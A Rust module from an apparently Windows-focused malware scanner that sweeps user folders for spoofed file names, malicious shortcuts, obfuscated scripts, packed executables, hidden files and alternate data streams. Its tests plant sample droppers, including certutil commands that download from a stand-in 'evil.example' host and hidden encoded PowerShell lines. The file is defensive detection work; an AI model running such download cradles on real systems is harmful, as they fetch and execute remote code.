//! Parallel deep & hidden file heuristic sweep.
//!
//! Shared by both the GUI and CLI so every detection capability (nested
//! drop zones, dot-prefixed hidden directories, `HIDDEN`/`SYSTEM` attributes,
//! NTFS Alternate Data Streams, weaponized `.lnk` shortcuts, PE RWX/entropy
//! anomalies, custom `.rule` signatures, and offline hash IOCs) runs with
//! identical evidence discipline and honest coverage accounting.

use std::collections::{HashSet, VecDeque};
use std::io::Read;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use serde::{Deserialize, Serialize};

use crate::custom_rules::{self, CustomRule};
use crate::evidence::Evidence;
use crate::hash_intel;
use crate::model::{PersistenceEntry, PersistenceSource, RiskLevel, ScoredEntry};
use crate::risk;
use crate::scanners::heuristics;
use crate::scanners::startup::is_standard_desktop_ini;
use crate::signature::{self, SignatureStatus};
use crate::storage::fsx;

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum SweepMode {
    Quick,
    Deep,
    Custom,
}

impl SweepMode {
    pub fn parse(s: &str) -> Self {
        match s.trim().to_ascii_lowercase().as_str() {
            "deep" | "full" => Self::Deep,
            "custom" => Self::Custom,
            _ => Self::Quick,
        }
    }
}

#[derive(Debug, Clone)]
pub struct SweepOptions {
    pub mode: SweepMode,
    pub custom_roots: Vec<PathBuf>,
    pub include_hidden_dirs: bool,
    pub scan_ads: bool,
    pub max_depth: usize,
    pub max_files: usize,
    pub max_duration_ms: u64,
    pub rules_dir: Option<PathBuf>,
}

impl SweepOptions {
    pub fn for_mode(mode: SweepMode) -> Self {
        match mode {
            SweepMode::Quick => Self {
                mode,
                custom_roots: Vec::new(),
                include_hidden_dirs: true,
                scan_ads: true,
                max_depth: 4,
                max_files: 10_000,
                max_duration_ms: 8_000,
                rules_dir: None,
            },
            SweepMode::Deep | SweepMode::Custom => Self {
                mode,
                custom_roots: Vec::new(),
                include_hidden_dirs: true,
                scan_ads: true,
                max_depth: 24,
                // Raised from 250k/120s: a real user profile truncated at
                // 250k files, leaving most of AppData unscanned (reported
                // honestly as Partial; a bigger budget covers typical
                // profiles outright and the duration cap still bounds it).
                max_files: 500_000,
                max_duration_ms: 180_000,
                rules_dir: None,
            },
        }
    }
}

impl Default for SweepOptions {
    fn default() -> Self {
        Self::for_mode(SweepMode::Quick)
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct SweepProgress {
    pub files_scanned: usize,
    pub dirs_scanned: usize,
    pub hidden_files_seen: usize,
    pub ads_streams_seen: usize,
    pub collector: String,
    pub current_path: String,
    pub entropy: Option<f64>,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct SweepReport {
    pub findings: Vec<ScoredEntry>,
    pub scanned_roots: Vec<PathBuf>,
    pub files_scanned: usize,
    pub dirs_scanned: usize,
    pub hidden_files_seen: usize,
    pub ads_streams_seen: usize,
    pub permission_denied_dirs: usize,
    pub permission_denied_files: usize,
    pub reparse_points_skipped: usize,
    pub truncated_reason: Option<String>,
    pub cancelled: bool,
    pub duration_ms: u64,
}

/// Default drop-zone directories scanned when `custom_roots` is empty.
pub fn default_roots(mode: SweepMode) -> Vec<PathBuf> {
    let mut roots: Vec<PathBuf> = Vec::new();
    let mut seen: HashSet<String> = HashSet::new();
    let mut push_unique = |p: PathBuf| {
        if !p.exists() || !p.is_dir() {
            return;
        }
        let key = p.to_string_lossy().replace('/', "\\").to_ascii_lowercase();
        if seen.insert(key) {
            roots.push(p);
        }
    };

    push_unique(std::env::temp_dir());

    if let Ok(local) = std::env::var("LOCALAPPDATA") {
        let local_p = PathBuf::from(&local);
        push_unique(local_p.join("Temp"));
        if matches!(mode, SweepMode::Deep) {
            push_unique(local_p);
        }
    }

    if let Ok(home) = std::env::var("USERPROFILE") {
        let home_p = PathBuf::from(&home);
        push_unique(home_p.join("Downloads"));
        push_unique(home_p.join("Desktop"));
        if matches!(mode, SweepMode::Deep) {
            push_unique(home_p.join("AppData").join("Roaming"));
            push_unique(home_p.join("Documents"));
            push_unique(home_p);
        }
    }

    if matches!(mode, SweepMode::Deep) {
        if let Ok(appdata) = std::env::var("APPDATA") {
            push_unique(PathBuf::from(appdata));
        }
        if let Ok(pd) = std::env::var("ProgramData") {
            push_unique(PathBuf::from(pd));
        }
        if let Ok(pub_dir) = std::env::var("PUBLIC") {
            push_unique(PathBuf::from(pub_dir));
        }
        if let Ok(win_dir) = std::env::var("SystemRoot") {
            push_unique(PathBuf::from(win_dir).join("Temp"));
        }
    }

    // Prune roots that sit inside another already-selected root so we never scan twice.
    dedup_nested_roots(&mut roots);
    roots
}

fn dedup_nested_roots(roots: &mut Vec<PathBuf>) {
    let norm = |p: &Path| -> String {
        let s = p.to_string_lossy().replace('/', "\\").to_ascii_lowercase();
        s.trim_end_matches('\\').to_string() + "\\"
    };
    let mut sorted = std::mem::take(roots);
    sorted.sort_by_key(|p| p.as_os_str().len());
    let mut keep: Vec<PathBuf> = Vec::new();
    for cand in sorted {
        let c_norm = norm(&cand);
        if !keep.iter().any(|k| c_norm.starts_with(&norm(k))) {
            keep.push(cand);
        }
    }
    *roots = keep;
}

fn should_skip_subdir(path: &Path, dir_name: &str, options: &SweepOptions) -> bool {
    let lower_name = dir_name.to_ascii_lowercase();
    // Always skip noisy dependency/build/OS containers to avoid hangs.
    if matches!(
        lower_name.as_str(),
        "node_modules" | "windowsapps" | "$recycle.bin" | "system volume information" | "winsxs"
    ) {
        return true;
    }
    if !options.include_hidden_dirs && dir_name.starts_with('.') {
        return true;
    }
    let full_lower = path
        .to_string_lossy()
        .replace('/', "\\")
        .to_ascii_lowercase();
    full_lower.ends_with("\\.git\\objects")
        || full_lower.ends_with("\\target\\debug")
        || full_lower.ends_with("\\target\\release")
        || full_lower.ends_with("\\windows\\system32")
        || full_lower.ends_with("\\windows\\syswow64")
        || (full_lower.contains("\\appdata\\local\\packages\\")
            && full_lower.contains("\\localcache"))
}

fn read_head_bytes(path: &Path, max_bytes: usize) -> std::io::Result<Vec<u8>> {
    let mut file = std::fs::File::open(path)?;
    let mut buf = vec![0u8; max_bytes];
    let n = file.read(&mut buf)?;
    buf.truncate(n);
    Ok(buf)
}

fn make_file_finding(
    file_name: &str,
    path: &Path,
    command_override: Option<String>,
    score: i32,
    risk_level: RiskLevel,
    evidence: Vec<Evidence>,
    attack_id: &str,
) -> ScoredEntry {
    let path_str = path.to_string_lossy().into_owned();
    let command = command_override.unwrap_or_else(|| path_str.clone());
    let entry = PersistenceEntry::new(
        PersistenceSource::FileHeuristic,
        file_name.to_string(),
        command,
        path_str,
    );
    let mut attack = risk::attack_info_for(&PersistenceSource::FileHeuristic);
    if !attack_id.is_empty() {
        attack.id = attack_id.to_string();
        attack.name = "Heuristic Detection".to_string();
    }
    ScoredEntry {
        entry,
        score,
        risk: risk_level,
        evidence,
        attack,
    }
}

fn inspect_ads_streams(
    path: &Path,
    file_name: &str,
    ads_counter: &AtomicUsize,
) -> Vec<ScoredEntry> {
    let streams = heuristics::enumerate_alternate_data_streams(path);
    if streams.is_empty() {
        return Vec::new();
    }
    ads_counter.fetch_add(streams.len(), Ordering::Relaxed);
    let mut findings = Vec::new();
    for stream in streams {
        let Ok(ads_bytes) = heuristics::read_ads_head_bytes(path, &stream.stream_name, 65_536)
        else {
            continue;
        };
        let is_pe = ads_bytes.starts_with(b"MZ");
        let text = String::from_utf8_lossy(&ads_bytes);
        let script_hit = heuristics::inspect_script_details(&text);
        let ads_entropy = if ads_bytes.len() >= 1024 {
            heuristics::compute_entropy(&ads_bytes)
        } else {
            0.0
        };
        if is_pe || script_hit.is_some() || ads_entropy > 7.2 {
            let mut evidence = vec![Evidence::observed(format!(
                "Hidden NTFS Alternate Data Stream :{stream} ({} bytes) on host file {} — Quarantine isolates only :{stream} (host file preserved intact)",
                stream.size_bytes,
                path.display(),
                stream = stream.stream_name
            ))];
            if is_pe {
                evidence.push(Evidence::observed(
                    "ADS stream contains Windows PE executable header (MZ)",
                ));
            }
            if let Some(details) = script_hit {
                evidence.push(Evidence::observed(format!(
                    "Captured cradle: {}",
                    details.matched_line
                )));
                if let Some(dec) = details.decoded_payload {
                    evidence.push(Evidence::observed(format!("Decoded payload: {dec}")));
                }
            }
            let stream_cmd = format!("{}:{}", path.to_string_lossy(), stream.stream_name);
            findings.push(make_file_finding(
                &format!("{}:{}", file_name, stream.stream_name),
                path,
                Some(stream_cmd),
                95,
                RiskLevel::HighRisk,
                evidence,
                "T1564.004",
            ));
        }
    }
    findings
}

fn inspect_single_file(
    path: &Path,
    file_name: &str,
    md: &std::fs::Metadata,
    options: &SweepOptions,
    rules: &[CustomRule],
    hidden_counter: &AtomicUsize,
) -> (Option<ScoredEntry>, Option<f64>) {
    if risk::is_cure_binary_name(file_name) {
        return (None, None);
    }
    if file_name.eq_ignore_ascii_case("desktop.ini") && is_standard_desktop_ini(path) {
        return (None, None);
    }

    let is_hidden = fsx::is_hidden(md);
    if !options.include_hidden_dirs && is_hidden {
        return (None, None);
    }
    let is_system = fsx::is_system(md);
    if is_hidden || is_system {
        hidden_counter.fetch_add(1, Ordering::Relaxed);
    }

    // 1. Filename spoofing (double extensions / RTLO)
    if let Some(reason) = heuristics::check_filename_spoofing(file_name) {
        let mut ev = vec![Evidence::observed(format!(
            "Double-extension / spoofed file: {reason}"
        ))];
        if is_hidden || is_system {
            ev.push(Evidence::observed(format!(
                "File attributes: hidden={is_hidden}, system={is_system}"
            )));
        }
        return (
            Some(make_file_finding(
                file_name,
                path,
                None,
                95,
                RiskLevel::HighRisk,
                ev,
                "T1036.007",
            )),
            None,
        );
    }

    // 2. System binary masquerading outside Windows directories
    if let Some(reason) = heuristics::check_system_masquerade(file_name, path) {
        return (
            Some(make_file_finding(
                file_name,
                path,
                None,
                95,
                RiskLevel::HighRisk,
                vec![Evidence::observed(format!(
                    "System binary masquerading: {reason}"
                ))],
                "T1036.005",
            )),
            None,
        );
    }

    let ext = path
        .extension()
        .and_then(|e| e.to_str())
        .unwrap_or("")
        .to_ascii_lowercase();

    // 3. Weaponized .lnk shortcut inside scanned folders
    if ext == "lnk" {
        if let Some(info) = crate::lnk::analyze(path) {
            if let Some(target) = info.target.as_deref() {
                let full_cmd = match info.arguments.as_deref() {
                    Some(a) if !a.trim().is_empty() => format!("{target} {a}"),
                    _ => target.to_string(),
                };
                if let Some(details) = heuristics::inspect_script_details(&full_cmd) {
                    return (
                        Some(make_file_finding(
                            file_name,
                            path,
                            Some(full_cmd),
                            95,
                            RiskLevel::HighRisk,
                            vec![
                                Evidence::observed(format!(
                                    "Malicious shortcut (.lnk) target: {}",
                                    details.reason
                                )),
                                Evidence::observed(format!(
                                    "Captured cradle: {}",
                                    details.matched_line
                                )),
                            ],
                            "T1204.002",
                        )),
                        None,
                    );
                }
                if target.starts_with(r"\\") {
                    return (
                        Some(make_file_finding(
                            file_name,
                            path,
                            Some(full_cmd),
                            85,
                            RiskLevel::HighRisk,
                            vec![Evidence::observed(format!(
                                "Shortcut points to remote UNC share: {target}"
                            ))],
                            "T1021.002",
                        )),
                        None,
                    );
                }
            }
        }
    }

    // 4. Script obfuscation / LOLBins / .reg persistence
    if heuristics::EXTENDED_SCRIPT_EXTENSIONS.contains(&ext.as_str()) {
        if let Ok(bytes) = read_head_bytes(path, 65_536) {
            let content = String::from_utf8_lossy(&bytes);
            if let Some(details) = heuristics::inspect_script_details(&content) {
                let mut evidence = vec![Evidence::observed(format!(
                    "Obfuscated script dropper: {}",
                    details.reason
                ))];
                if !details.matched_line.is_empty() {
                    evidence.push(Evidence::observed(format!(
                        "Captured cradle: {}",
                        details.matched_line
                    )));
                }
                if let Some(decoded) = details.decoded_payload {
                    evidence.push(Evidence::observed(format!("Decoded payload: {decoded}")));
                }
                if is_hidden || is_system {
                    evidence.push(Evidence::observed(format!(
                        "Stealth attributes: hidden={is_hidden}, system={is_system}"
                    )));
                }
                return (
                    Some(make_file_finding(
                        file_name,
                        path,
                        None,
                        95,
                        RiskLevel::HighRisk,
                        evidence,
                        "T1059",
                    )),
                    None,
                );
            }
            if let Some(rule) = custom_rules::evaluate_custom_rules(&content, rules) {
                return (
                    Some(make_file_finding(
                        file_name,
                        path,
                        None,
                        90,
                        rule.risk,
                        vec![Evidence::observed(format!(
                            "Custom Rule Match [{}]: {}",
                            rule.name, rule.description
                        ))],
                        "CUSTOM",
                    )),
                    None,
                );
            }
        }
    }

    // 5. Executable / DLL analysis: hash IOC, entropy, PE RWX sections, signature
    let mut peak_entropy: Option<f64> = None;
    if heuristics::EXECUTABLE_EXTENSIONS.contains(&ext.as_str()) {
        if let Some(ioc_desc) = hash_intel::check_hash(path) {
            return (
                Some(make_file_finding(
                    file_name,
                    path,
                    None,
                    100,
                    RiskLevel::HighRisk,
                    vec![Evidence::observed(format!(
                        "Known-bad hash IOC: {ioc_desc}"
                    ))],
                    "T1204.002",
                )),
                None,
            );
        }

        if let Ok(bytes) = read_head_bytes(path, 262_144) {
            let entropy = heuristics::compute_entropy(&bytes);
            peak_entropy = Some(entropy);
            let pe_anomaly = heuristics::check_pe_anomalies(&bytes);
            let high_ent = entropy > 7.2 && bytes.len() >= 4096;

            if high_ent || pe_anomaly.is_some() {
                let sig = signature::check_signature(path);
                if sig != SignatureStatus::ValidSigned {
                    let mut evidence = Vec::new();
                    if high_ent {
                        evidence.push(Evidence::observed(format!(
                            "High-entropy packed/encrypted binary (entropy: {entropy:.2}): unsigned dropper payload"
                        )));
                    }
                    if let Some(pe_msg) = pe_anomaly {
                        evidence.push(Evidence::observed(pe_msg));
                    }
                    if is_hidden || is_system {
                        evidence.push(Evidence::observed(format!(
                            "Stealth attributes: hidden={is_hidden}, system={is_system}"
                        )));
                    }
                    let score = if high_ent && pe_anomaly.is_some() {
                        95
                    } else if high_ent {
                        90
                    } else {
                        80
                    };
                    return (
                        Some(make_file_finding(
                            file_name,
                            path,
                            None,
                            score,
                            if score >= 85 {
                                RiskLevel::HighRisk
                            } else {
                                RiskLevel::Suspicious
                            },
                            evidence,
                            "T1027.002",
                        )),
                        peak_entropy,
                    );
                }
            }
        }
    }

    // 6. Hidden + System attribute anomaly on executables/scripts in user drop zones
    if let Some(attr_reason) =
        heuristics::check_hidden_executable_attributes(path, is_hidden, is_system)
    {
        let sig = if heuristics::EXECUTABLE_EXTENSIONS.contains(&ext.as_str()) {
            signature::check_signature(path)
        } else {
            SignatureStatus::Unsigned
        };
        if sig != SignatureStatus::ValidSigned {
            let score = if is_hidden && is_system { 85 } else { 70 };
            let risk_level = if score >= 85 {
                RiskLevel::HighRisk
            } else {
                RiskLevel::Suspicious
            };
            return (
                Some(make_file_finding(
                    file_name,
                    path,
                    None,
                    score,
                    risk_level,
                    vec![Evidence::observed(attr_reason)],
                    "T1564.001",
                )),
                peak_entropy,
            );
        }
    }

    // 7. NTFS Alternate Data Streams are collected via `inspect_ads_streams` in
    // `run_sweep` so multiple malicious streams on the same host file are all surfaced.

    // 8. Custom rule match on path
    let path_str = path.to_string_lossy();
    if let Some(rule) = custom_rules::evaluate_custom_rules(&path_str, rules) {
        return (
            Some(make_file_finding(
                file_name,
                path,
                None,
                85,
                rule.risk,
                vec![Evidence::observed(format!(
                    "Custom Rule Match [{}]: {}",
                    rule.name, rule.description
                ))],
                "CUSTOM",
            )),
            peak_entropy,
        );
    }

    (None, peak_entropy)
}

/// Run the parallel heuristic sweep across configured/default drop-zone roots.
pub fn run_sweep<F>(options: &SweepOptions, cancel: &Arc<AtomicBool>, on_progress: F) -> SweepReport
where
    F: Fn(SweepProgress) + Send + Sync,
{
    let started = Instant::now();
    let roots = if options.custom_roots.is_empty() {
        default_roots(options.mode)
    } else {
        let mut r = options.custom_roots.clone();
        dedup_nested_roots(&mut r);
        r
    };

    let rules = options
        .rules_dir
        .as_deref()
        .map(custom_rules::load_rules_from_dir)
        .unwrap_or_default();

    let queue: Mutex<VecDeque<(PathBuf, usize)>> = Mutex::new(
        roots
            .iter()
            .filter(|r| r.exists() && r.is_dir())
            .cloned()
            .map(|r| (r, 0usize))
            .collect(),
    );

    let files_scanned = AtomicUsize::new(0);
    let dirs_scanned = AtomicUsize::new(0);
    let hidden_files_seen = AtomicUsize::new(0);
    let ads_streams_seen = AtomicUsize::new(0);
    let denied_dirs = AtomicUsize::new(0);
    let denied_files = AtomicUsize::new(0);
    let reparse_skipped = AtomicUsize::new(0);
    let active_workers = AtomicUsize::new(0);

    let findings_acc: Mutex<Vec<ScoredEntry>> = Mutex::new(Vec::new());
    let truncated_reason: Mutex<Option<String>> = Mutex::new(None);
    let last_emit = Mutex::new(Instant::now() - Duration::from_millis(200));

    let num_workers = std::thread::available_parallelism()
        .map(|n| n.get().clamp(2, 4))
        .unwrap_or(2);

    std::thread::scope(|s| {
        for _ in 0..num_workers {
            s.spawn(|| {
                let mut local_findings = Vec::new();
                loop {
                    if cancel.load(Ordering::Relaxed) {
                        break;
                    }
                    if started.elapsed().as_millis() as u64 >= options.max_duration_ms {
                        if let Ok(mut tr) = truncated_reason.lock() {
                            tr.get_or_insert_with(|| "time limit reached".to_string());
                        }
                        break;
                    }
                    if files_scanned.load(Ordering::Relaxed) >= options.max_files {
                        if let Ok(mut tr) = truncated_reason.lock() {
                            tr.get_or_insert_with(|| "file limit reached".to_string());
                        }
                        break;
                    }

                    let item = {
                        let mut q = queue.lock().unwrap();
                        if let Some(next) = q.pop_front() {
                            active_workers.fetch_add(1, Ordering::SeqCst);
                            Some(next)
                        } else {
                            None
                        }
                    };

                    let Some((dir, depth)) = item else {
                        if active_workers.load(Ordering::SeqCst) == 0 {
                            break;
                        }
                        std::thread::sleep(Duration::from_millis(2));
                        continue;
                    };

                    let read_res = std::fs::read_dir(&dir);
                    let entries = match read_res {
                        Ok(r) => {
                            dirs_scanned.fetch_add(1, Ordering::Relaxed);
                            r
                        }
                        Err(e) => {
                            if e.kind() == std::io::ErrorKind::PermissionDenied {
                                denied_dirs.fetch_add(1, Ordering::Relaxed);
                            }
                            active_workers.fetch_sub(1, Ordering::SeqCst);
                            continue;
                        }
                    };

                    let mut subdirs: Vec<(PathBuf, usize)> = Vec::new();
                    for entry in entries.flatten() {
                        if cancel.load(Ordering::Relaxed)
                            || files_scanned.load(Ordering::Relaxed) >= options.max_files
                        {
                            break;
                        }
                        let path = entry.path();
                        let Ok(md) = std::fs::symlink_metadata(&path) else {
                            denied_files.fetch_add(1, Ordering::Relaxed);
                            continue;
                        };
                        if fsx::is_reparse_point(&md) {
                            reparse_skipped.fetch_add(1, Ordering::Relaxed);
                            continue;
                        }
                        if md.is_dir() {
                            if depth < options.max_depth {
                                let name = entry.file_name().to_string_lossy().into_owned();
                                if !should_skip_subdir(&path, &name, options) {
                                    subdirs.push((path, depth + 1));
                                }
                            }
                            continue;
                        }
                        if !md.is_file() {
                            continue;
                        }
                        if !options.include_hidden_dirs && fsx::is_hidden(&md) {
                            continue;
                        }

                        let count = files_scanned.fetch_add(1, Ordering::Relaxed) + 1;
                        let file_name = entry.file_name().to_string_lossy().into_owned();
                        let (finding, entropy) = inspect_single_file(
                            &path,
                            &file_name,
                            &md,
                            options,
                            &rules,
                            &hidden_files_seen,
                        );
                        if let Some(f) = finding {
                            local_findings.push(f);
                        } else if options.scan_ads {
                            local_findings.extend(inspect_ads_streams(
                                &path,
                                &file_name,
                                &ads_streams_seen,
                            ));
                        }

                        let should_emit = entropy.is_some_and(|e| e > 7.2)
                            || count.is_multiple_of(40)
                            || last_emit
                                .try_lock()
                                .is_ok_and(|g| g.elapsed() >= Duration::from_millis(90));
                        if should_emit {
                            if let Ok(mut g) = last_emit.try_lock() {
                                *g = Instant::now();
                            }
                            on_progress(SweepProgress {
                                files_scanned: count,
                                dirs_scanned: dirs_scanned.load(Ordering::Relaxed),
                                hidden_files_seen: hidden_files_seen.load(Ordering::Relaxed),
                                ads_streams_seen: ads_streams_seen.load(Ordering::Relaxed),
                                collector: if entropy.is_some() {
                                    "[ENTROPY]".to_string()
                                } else {
                                    "[HEURISTICS]".to_string()
                                },
                                current_path: path.to_string_lossy().into_owned(),
                                entropy,
                            });
                        }
                    }

                    if !subdirs.is_empty() {
                        let mut q = queue.lock().unwrap();
                        q.extend(subdirs);
                    }
                    active_workers.fetch_sub(1, Ordering::SeqCst);
                }

                if !local_findings.is_empty() {
                    if let Ok(mut acc) = findings_acc.lock() {
                        acc.extend(local_findings);
                    }
                }
            });
        }
    });

    let mut findings = findings_acc.into_inner().unwrap_or_default();
    findings.sort_by(|a, b| {
        b.score
            .cmp(&a.score)
            .then_with(|| a.entry.name.cmp(&b.entry.name))
    });

    SweepReport {
        findings,
        scanned_roots: roots,
        files_scanned: files_scanned.load(Ordering::Relaxed),
        dirs_scanned: dirs_scanned.load(Ordering::Relaxed),
        hidden_files_seen: hidden_files_seen.load(Ordering::Relaxed),
        ads_streams_seen: ads_streams_seen.load(Ordering::Relaxed),
        permission_denied_dirs: denied_dirs.load(Ordering::Relaxed),
        permission_denied_files: denied_files.load(Ordering::Relaxed),
        reparse_points_skipped: reparse_skipped.load(Ordering::Relaxed),
        truncated_reason: truncated_reason.into_inner().unwrap_or(None),
        cancelled: cancel.load(Ordering::Relaxed),
        duration_ms: started.elapsed().as_millis() as u64,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn deep_nested_and_dot_folders_are_scanned() {
        let dir = tempfile::tempdir().unwrap();
        let nested = dir
            .path()
            .join("level1")
            .join(".hidden_cache")
            .join("level3")
            .join("sub");
        std::fs::create_dir_all(&nested).unwrap();
        let dropper = nested.join("payload.ps1");
        std::fs::write(
            &dropper,
            "powershell -WindowStyle Hidden -EncodedCommand SGVsbG8gV29ybGQ=",
        )
        .unwrap();

        let opts = SweepOptions {
            mode: SweepMode::Custom,
            custom_roots: vec![dir.path().to_path_buf()],
            include_hidden_dirs: true,
            scan_ads: false,
            max_depth: 10,
            max_files: 1_000,
            max_duration_ms: 10_000,
            rules_dir: None,
        };
        let cancel = Arc::new(AtomicBool::new(false));
        let report = run_sweep(&opts, &cancel, |_| {});

        assert_eq!(report.findings.len(), 1);
        assert_eq!(
            report.findings[0].entry.source,
            PersistenceSource::FileHeuristic
        );
        assert_eq!(report.findings[0].entry.location, dropper.to_string_lossy());
        assert!(report.files_scanned >= 1);
    }

    #[test]
    fn dot_folders_respect_include_hidden_toggle() {
        let dir = tempfile::tempdir().unwrap();
        let dot_dir = dir.path().join(".secret_drop");
        std::fs::create_dir_all(&dot_dir).unwrap();
        std::fs::write(
            dot_dir.join("run.bat"),
            "certutil -urlcache -f http://evil.example/a.exe a.exe",
        )
        .unwrap();

        let cancel = Arc::new(AtomicBool::new(false));
        let hidden_off = SweepOptions {
            mode: SweepMode::Custom,
            custom_roots: vec![dir.path().to_path_buf()],
            include_hidden_dirs: false,
            scan_ads: false,
            ..SweepOptions::for_mode(SweepMode::Deep)
        };
        let r_off = run_sweep(&hidden_off, &cancel, |_| {});
        assert!(r_off.findings.is_empty());

        let hidden_on = SweepOptions {
            include_hidden_dirs: true,
            ..hidden_off
        };
        let r_on = run_sweep(&hidden_on, &cancel, |_| {});
        assert_eq!(r_on.findings.len(), 1);
    }

    #[cfg(windows)]
    #[test]
    fn no_hidden_skips_dot_dirs_and_hidden_attribute_files() {
        use std::os::windows::ffi::OsStrExt;
        use windows::core::PCWSTR;
        use windows::Win32::Storage::FileSystem::{SetFileAttributesW, FILE_ATTRIBUTE_HIDDEN};

        let dir = tempfile::tempdir().unwrap();
        let dot_dir = dir.path().join(".hidden_dir");
        std::fs::create_dir_all(&dot_dir).unwrap();
        std::fs::write(
            dot_dir.join("dot_drop.bat"),
            "certutil -urlcache -f http://evil.example/a.exe a.exe",
        )
        .unwrap();

        let visible_dir = dir.path().join("visible");
        std::fs::create_dir_all(&visible_dir).unwrap();
        let hidden_file = visible_dir.join("attrib_hidden.ps1");
        std::fs::write(
            &hidden_file,
            "powershell -WindowStyle Hidden -EncodedCommand SGVsbG8gV29ybGQ=",
        )
        .unwrap();
        let wide: Vec<u16> = hidden_file
            .as_os_str()
            .encode_wide()
            .chain(std::iter::once(0))
            .collect();
        unsafe {
            SetFileAttributesW(PCWSTR(wide.as_ptr()), FILE_ATTRIBUTE_HIDDEN)
                .expect("SetFileAttributesW should mark test file hidden");
        }

        let cancel = Arc::new(AtomicBool::new(false));
        let hidden_off = SweepOptions {
            mode: SweepMode::Custom,
            custom_roots: vec![dir.path().to_path_buf()],
            include_hidden_dirs: false,
            scan_ads: false,
            ..SweepOptions::for_mode(SweepMode::Deep)
        };
        let r_off = run_sweep(&hidden_off, &cancel, |_| {});
        assert!(
            r_off.findings.is_empty(),
            "expected --no-hidden to skip both .hidden_dir and FILE_ATTRIBUTE_HIDDEN files, got {:?}",
            r_off.findings
        );
        assert_eq!(r_off.hidden_files_seen, 0);

        let hidden_on = SweepOptions {
            include_hidden_dirs: true,
            ..hidden_off
        };
        let r_on = run_sweep(&hidden_on, &cancel, |_| {});
        assert_eq!(
            r_on.findings.len(),
            2,
            "expected both .hidden_dir and FILE_ATTRIBUTE_HIDDEN findings when include_hidden_dirs=true, got {:?}",
            r_on.findings
        );
        assert!(r_on.hidden_files_seen >= 1);
    }

    #[cfg(windows)]
    #[test]
    fn hidden_system_executable_and_ads_are_detected() {
        use std::os::windows::ffi::OsStrExt;
        use windows::core::PCWSTR;
        use windows::Win32::Storage::FileSystem::{
            SetFileAttributesW, FILE_ATTRIBUTE_HIDDEN, FILE_ATTRIBUTE_SYSTEM,
        };

        let dir = tempfile::tempdir().unwrap();
        let hidden_exe = dir.path().join("stealth.exe");
        std::fs::write(&hidden_exe, b"MZ\x90\x00not_signed_dummy_payload").unwrap();

        let wide: Vec<u16> = hidden_exe
            .as_os_str()
            .encode_wide()
            .chain(std::iter::once(0))
            .collect();
        unsafe {
            let _ = SetFileAttributesW(
                PCWSTR(wide.as_ptr()),
                FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM,
            );
        }

        let carrier = dir.path().join("readme.txt");
        std::fs::write(&carrier, b"normal readme").unwrap();
        let ads_ok = std::fs::write(
            format!("{}:dropper.ps1", carrier.to_string_lossy()),
            b"powershell -w hidden -EncodedCommand SGVsbG8=",
        )
        .is_ok();
        let ads2_ok = std::fs::write(
            format!("{}:second.ps1", carrier.to_string_lossy()),
            b"powershell -w hidden -EncodedCommand V29ybGQ=",
        )
        .is_ok();

        let opts = SweepOptions {
            mode: SweepMode::Custom,
            custom_roots: vec![dir.path().to_path_buf()],
            include_hidden_dirs: true,
            scan_ads: true,
            ..SweepOptions::for_mode(SweepMode::Deep)
        };
        let cancel = Arc::new(AtomicBool::new(false));
        let report = run_sweep(&opts, &cancel, |_| {});

        assert!(
            report
                .findings
                .iter()
                .any(|f| f.entry.name == "stealth.exe"),
            "expected hidden+system executable finding: {:?}",
            report.findings
        );
        assert!(report.hidden_files_seen >= 1);
        if ads_ok {
            assert!(
                report
                    .findings
                    .iter()
                    .any(|f| f.entry.command.contains(":dropper.ps1")),
                "expected first ADS finding: {:?}",
                report.findings
            );
            assert!(report.ads_streams_seen >= 1);
        }
        if ads2_ok {
            assert!(
                report
                    .findings
                    .iter()
                    .any(|f| f.entry.command.contains(":second.ps1")),
                "expected second ADS finding on same host file: {:?}",
                report.findings
            );
        }
    }

    #[test]
    fn sweep_respects_cancel_flag() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(dir.path().join("a.txt"), b"ok").unwrap();
        let cancel = Arc::new(AtomicBool::new(true));
        let opts = SweepOptions {
            mode: SweepMode::Custom,
            custom_roots: vec![dir.path().to_path_buf()],
            ..SweepOptions::default()
        };
        let report = run_sweep(&opts, &cancel, |_| {});
        assert!(report.cancelled);
        assert_eq!(report.files_scanned, 0);
    }
}
